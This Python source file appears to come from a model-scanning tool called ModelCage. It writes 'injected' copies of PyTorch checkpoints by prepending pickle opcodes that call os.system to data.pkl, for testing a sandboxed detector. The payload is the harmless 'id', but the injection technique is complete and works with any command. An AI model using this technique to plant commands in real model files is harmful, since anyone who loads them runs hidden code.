"""Build a demo "injected" checkpoint: a real benign PyTorch file plus a harmless payload.

This is how the research datasets create injected malicious samples: a few pickle
opcodes are put in front of the checkpoint's data.pkl, so loading the file runs
``os.system(<command>)`` and then loads the original weights as normal.

The payload here is fixed and harmless: ``id`` (prints the current user). It runs
only when the file is *loaded*, which ModelCage does only inside its sandbox.
This tool never loads anything: it rewrites bytes.

    python -m modelcage.demo inject <benign pytorch_model.bin> <output.bin>
"""
import argparse
import struct
from pathlib import Path
import zipfile

COMMAND = 'id'


def payload(command=COMMAND):
    """PROTO 2, GLOBAL os.system, BINUNICODE command, TUPLE1, REDUCE, POP."""
    text = command.encode()
    return b'\x80\x02cos\nsystem\nX' + struct.pack('<I', len(text)) + text + b'\x85R0'


def inject(source, target):
    source, target = Path(source), Path(target)
    if target.exists():
        raise FileExistsError(target)
    if not zipfile.is_zipfile(source):
        # Legacy torch.save format: consecutive pickles, the first holds the magic
        # number. Loading reads that pickle first, so the payload goes in front of it.
        if source.read_bytes()[:2] != b'\x80\x02':
            raise ValueError('not a PyTorch checkpoint (neither zip nor legacy pickle format)')
        with source.open('rb') as stream, target.open('wb') as out:
            out.write(payload())
            while chunk := stream.read(1 << 20):
                out.write(chunk)
        return target
    with zipfile.ZipFile(source) as archive:
        pickles = [i for i in archive.infolist() if i.filename.endswith('/data.pkl')]
        if len(pickles) != 1:
            raise ValueError('expected a PyTorch zip checkpoint with one data.pkl')
        with zipfile.ZipFile(target, 'w', zipfile.ZIP_STORED) as out:
            for item in archive.infolist():
                data = archive.read(item)
                if item is pickles[0]:
                    data = payload() + data
                out.writestr(item.filename, data)
    return target


def main():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    commands = parser.add_subparsers(dest='command', required=True)
    make = commands.add_parser('inject', help='Write an injected copy of a benign PyTorch checkpoint')
    make.add_argument('source', type=Path)
    make.add_argument('target', type=Path)
    args = parser.parse_args()
    print(inject(args.source, args.target))


if __name__ == '__main__':
    main()
